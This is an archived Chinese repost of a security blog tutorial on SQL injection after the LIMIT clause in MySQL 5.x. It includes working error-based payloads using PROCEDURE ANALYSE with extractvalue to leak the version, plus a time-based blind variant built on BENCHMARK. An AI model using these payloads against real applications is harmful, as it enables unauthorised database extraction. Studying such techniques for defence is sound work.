---
title: '[转载]SQL Injections in MySQL LIMIT clause'
author: Tuuu Nya
blog_name: Tuuu Nya's blog
blog_url: http://www.hackersb.cn/
source_url: http://www.hackersb.cn/study/121.html
published_at: '2016-04-11'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- hexo
- hexo-theme
- hexo-blog
- limit注入
- mysql注入
summary: Security researcher
license: 版权归原作者所有
content_hash: sha256:0a018d7fc97c25fe88095a6d003052e3c19c2224cbbb4cb590543512f0521088
---

> **原文标题**：[转载]SQL Injections in MySQL LIMIT clause
> **作者 / 博客**：Tuuu Nya（[Tuuu Nya's blog](http://www.hackersb.cn/)）
> **原文链接**：<http://www.hackersb.cn/study/121.html>
> **发布日期**：2016-04-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

from:<https://rateip.com/blog/sql-injections-in-mysql-limit-clause/>

此方法适用于MySQL 5.x中，在limit语句后面的注入

例如：

```
SELECT field FROM table WHERE id > 0 ORDER BY id LIMIT injection_point
```

上面的语句包含了ORDER BY，MySQL当中UNION语句不能在ORDER BY的后面，否则利用UNION很容易就可以读取数据了，看看在MySQL 5中的SELECT语法：

```
SELECT
    [ALL | DISTINCT | DISTINCTROW ]
      [HIGH_PRIORITY]
      [STRAIGHT_JOIN]
      [SQL_SMALL_RESULT] [SQL_BIG_RESULT] [SQL_BUFFER_RESULT]
      [SQL_CACHE | SQL_NO_CACHE] [SQL_CALC_FOUND_ROWS]
    select_expr [, select_expr ...]
    [FROM table_references
    [WHERE where_condition]
    [GROUP BY {col_name | expr | position}
      [ASC | DESC], ... [WITH ROLLUP]]
    [HAVING where_condition]
    [ORDER BY {col_name | expr | position}
      [ASC | DESC], ...]
    [LIMIT {[offset,] row_count | row_count OFFSET offset}]
    [PROCEDURE procedure_name(argument_list)]
    [INTO OUTFILE 'file_name' export_options
      | INTO DUMPFILE 'file_name'
      | INTO var_name [, var_name]]
    [FOR UPDATE | LOCK IN SHARE MODE]]
```

在LIMIT后面可以跟两个函数，PROCEDURE 和 INTO，INTO除非有写入shell的权限，否则是无法利用的，那么使用PROCEDURE函数能否注入呢？

Let’s give it a try:

```
mysql> SELECT field FROM table where id > 0 ORDER BY id LIMIT 1,1 PROCEDURE ANALYSE(1);

ERROR 1386 (HY000): Can't use ORDER clause with this procedure
```

ANALYSE可以有两个参数：

```
mysql> SELECT field FROM table where id > 0 ORDER BY id LIMIT 1,1 PROCEDURE ANALYSE(1,1);

ERROR 1386 (HY000): Can't use ORDER clause with this procedure
```

看起来并不是很好，继续尝试：

```
mysql> SELECT field from table where id > 0 order by id LIMIT 1,1 procedure analyse((select IF(MID(version(),1,1) LIKE 5, sleep(5),1)),1);
```

但是立即返回了一个错误信息：

```
ERROR 1108 (HY000): Incorrect parameters to procedure 'analyse'
```

sleep函数肯定没有执行，但是最终我还是找到了可以攻击的方式：

```
mysql> SELECT field FROM user WHERE id >0 ORDER BY id LIMIT 1,1 procedure analyse(extractvalue(rand(),concat(0x3a,version())),1);

ERROR 1105 (HY000): XPATH syntax error: ':5.5.41-0ubuntu0.14.04.1'
```

如果不支持报错注入的话，还可以基于时间注入：

```
SELECT field FROM table WHERE id > 0 ORDER BY id LIMIT 1,1 PROCEDURE analyse((select extractvalue(rand(),concat(0x3a,(IF(MID(version(),1,1) LIKE 5, BENCHMARK(5000000,SHA1(1)),1))))),1)
```

直接使用sleep不行，需要用BENCHMARK代替。

转载自乌云zone：<http://zone.wooyun.org/content/18220>
